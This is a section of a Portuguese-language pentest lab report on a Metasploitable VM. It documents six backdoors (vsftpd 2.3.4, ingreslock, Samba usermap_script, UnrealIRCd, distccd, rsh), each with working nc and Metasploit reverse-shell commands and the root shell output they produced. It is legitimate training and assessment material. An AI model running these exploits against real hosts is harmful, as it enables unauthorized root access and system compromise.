[← Voltar ao Relatório Principal](../README.md)

---

# 02 — Backdoors & Shells Root

> *"6 portas de entrada diretas para root — sem precisar de senha."*

<p>
  <img src="https://img.shields.io/badge/SEVERIDADE-CRÍTICA-black?style=for-the-badge" alt="Crítico"/>
  <img src="https://img.shields.io/badge/SHELLS_ROOT-6-black?style=for-the-badge&logo=gnometerminal&logoColor=lime" alt="6 shells"/>
  <img src="https://img.shields.io/badge/AUTENTICAÇÃO-NENHUMA-black?style=for-the-badge" alt="Sem auth"/>
</p>

---

## Resumo de Backdoors

| # | Backdoor | Porta | CVE | Acesso | Prova |
|:-:|:---------|:-----:|:----|:------:|:-----:|
| 1 | vsftpd 2.3.4 Smiley | `6200` | CVE-2011-2523 | `root` | [screenshot](#-1--vsftpd-234-smiley-backdoor) |
| 2 | ingreslock bindshell | `1524` | — | `root` | [log](#-2--ingreslock-bindshell-1524tcp) |
| 3 | Samba usermap_script | `445` | CVE-2007-2447 | `root` | [screenshot](#-3--samba-usermap_script-cve-2007-2447) |
| 4 | UnrealIRCd 3.2.8.1 | `6667` | CVE-2010-2075 | `root` | [screenshot](#-4--unrealircd-3281-backdoor) |
| 5 | distccd RCE | `3632` | CVE-2004-2687 | `daemon` | [log](#-5--distccd-cve-2004-2687) |
| 6 | R-services (rsh) | `514` | — | `root` | [log](#-6--r-services-rshdrlogin) |

---

## 🔓 1 — vsftpd 2.3.4 (Smiley Backdoor)

> Um `:)` no campo de usuário abre o portal.

| Campo | Detalhe |
|:------|:--------|
| **CVE** | CVE-2011-2523 |
| **Porta** | `21/tcp` → spawna bindshell em `6200/tcp` |
| **Impacto** | Shell root sem autenticação |

### Reprodução

```bash
# Passo 1: Trigger — enviar username com smiley ":)"
printf "USER test:)\nPASS whatever\n" | nc -nv 192.168.100.227 21

# Passo 2: Conectar à shell spawned
nc -nv 192.168.100.227 6200
```

### Resultado

```
id
uid=0(root) gid=0(root)

uname -a && whoami && hostname && pwd
Linux metasploitable 2.6.24-16-server #1 SMP ... i686 GNU/Linux
root
metasploitable
/
```

### 📸 Prova Visual

![vsftpd root shell](../assets/vsftpd-root-shell.png)

<details>
<summary>📋 <b>Revalidação — Março 2026 05:34</b></summary>

```
# FTP trigger
220 (vsFTPd 2.3.4)
331 Please specify the password.
500 OOPS: priv_sock_get_result

# Shell interaction (porta 6200)
uid=0(root) gid=0(root)
Linux metasploitable 2.6.24-16-server ... i686 GNU/Linux
root
metasploitable
/
```

</details>

> 📄 Evidência: [`logs/vsftpd_shell.txt`](../logs/vsftpd_shell.txt)

---

## 🔓 2 — ingreslock Bindshell (1524/tcp)

> Porta 1524 já vem com root shell pré-spawned — basta conectar.

| Campo | Detalhe |
|:------|:--------|
| **CVE** | N/A (backdoor intencional) |
| **Porta** | `1524/tcp` |
| **Impacto** | Root shell instantânea |

### Reprodução

```bash
# Conectar diretamente na porta 1524
nc 192.168.100.227 1524
```

### Resultado

```
root@metasploitable:/# id
uid=0(root) gid=0(root) groups=0(root)

root@metasploitable:/# uname -a
Linux metasploitable 2.6.24-16-server #1 SMP ... i686 GNU/Linux

root@metasploitable:/# ls /root
Desktop  reset_logs.sh  vnc.log
```

> 📄 Evidência: [`logs/ingreslock_shell.txt`](../logs/ingreslock_shell.txt)

---

## 🔓 3 — Samba usermap_script (CVE-2007-2447)

> Injeção de comando via mapeamento de nomes de usuário no SMB.

| Campo | Detalhe |
|:------|:--------|
| **CVE** | CVE-2007-2447 |
| **Porta** | `139/445/tcp` |
| **Módulo** | `exploit/multi/samba/usermap_script` |
| **Impacto** | Root shell via reverse connection |

### Reprodução

```bash
msfconsole -q -x "
  use exploit/multi/samba/usermap_script;
  set RHOSTS 192.168.100.227;
  set PAYLOAD cmd/unix/reverse;
  set LHOST 10.0.0.1;
  set LPORT 5555;
  run;
"
```

### Resultado

```
uid=0(root) gid=0(root)
Linux metasploitable 2.6.24-16-server ... i686 GNU/Linux
whoami -> root
```

### 📸 Prova Visual

![Samba root shell](../assets/samba-root.png)

> 📄 Evidência: [`logs/samba_usermap.txt`](../logs/samba_usermap.txt)

---

## 🔓 4 — UnrealIRCd 3.2.8.1 Backdoor

> Backdoor embutido no código-fonte do IRC daemon — executa comandos via prefixo `AB;`.

| Campo | Detalhe |
|:------|:--------|
| **CVE** | CVE-2010-2075 |
| **Porta** | `6667/tcp` |
| **Módulo** | `exploit/unix/irc/unreal_ircd_3281_backdoor` |
| **Impacto** | Root shell via reverse connection |

### Reprodução

```bash
msfconsole -q -x "
  use exploit/unix/irc/unreal_ircd_3281_backdoor;
  set RHOSTS 192.168.100.227;
  set PAYLOAD cmd/unix/reverse;
  set LHOST 10.0.0.1;
  set LPORT 7777;
  run;
"
```

### Resultado

```
uid=0(root) gid=0(root)
whoami -> root
uname -a -> Linux metasploitable 2.6.24-16-server ... i686 GNU/Linux
```

### 📸 Prova Visual

![UnrealIRCd root](../assets/unreal-root.png)

> 📄 Evidência: [`logs/unrealircd_backdoor.txt`](../logs/unrealircd_backdoor.txt)

---

## 🔓 5 — distccd (CVE-2004-2687)

> Compilador distribuído aceita execução de comandos arbitrários sem autenticação.

| Campo | Detalhe |
|:------|:--------|
| **CVE** | CVE-2004-2687 |
| **Porta** | `3632/tcp` |
| **Impacto** | Shell como `daemon` (uid=1) |

### Confirmação via NSE

```bash
sudo nmap -p 3632 --script distcc-cve2004-2687 192.168.100.227
```

```
PORT     STATE SERVICE
3632/tcp open  distccd
| distcc-cve2004-2687:
|   VULNERABLE:
|   distcc Daemon Command Execution
|     State: VULNERABLE (Exploitable)
|     IDs:  CVE:CVE-2004-2687
|     Risk factor: High
|     Extra information:
|       uid=1(daemon) gid=1(daemon) groups=1(daemon)
```

### Reverse Shell via Metasploit

```bash
msfconsole -q -x "
  use exploit/unix/misc/distcc_exec;
  set RHOSTS 192.168.100.227;
  set PAYLOAD cmd/unix/reverse;
  set LHOST 10.0.0.1;
  set LPORT 6666;
  run;
"
```

> **Nota:** Shell obtida como `daemon` (não root), mas suficiente para escalação de privilégios.

> 📄 Evidência: [`logs/distccd_rce.txt`](../logs/distccd_rce.txt) · [`logs/distccd_shell.txt`](../logs/distccd_shell.txt)

---

## 🔓 6 — R-services (rshd/rlogin)

> Serviços legados de acesso remoto **sem autenticação** — root via `rsh`.

| Campo | Detalhe |
|:------|:--------|
| **Portas** | `512-514/tcp` |
| **Impacto** | Root shell sem credenciais |

### Reprodução

```bash
rsh -l root 192.168.100.227 'id && uname -a && whoami && hostname && pwd'
```

### Resultado

```
uid=0(root) gid=0(root) groups=0(root)
Linux metasploitable 2.6.24-16-server #1 SMP ... i686 GNU/Linux
root
metasploitable
/root
```

> 📄 Evidência: [`logs/rsh_root.txt`](../logs/rsh_root.txt)

---

## Impacto Combinado

![Cadeia de Ataque - Backdoors](../assets/diagrams/02-backdoors.png)


> **6 caminhos independentes para root** — comprometer qualquer um deles é suficiente para domínio total do sistema.

---

[⬅️ Anterior: Reconhecimento](01-reconhecimento.md) · [➡️ Próximo: Credenciais](03-credenciais.md)
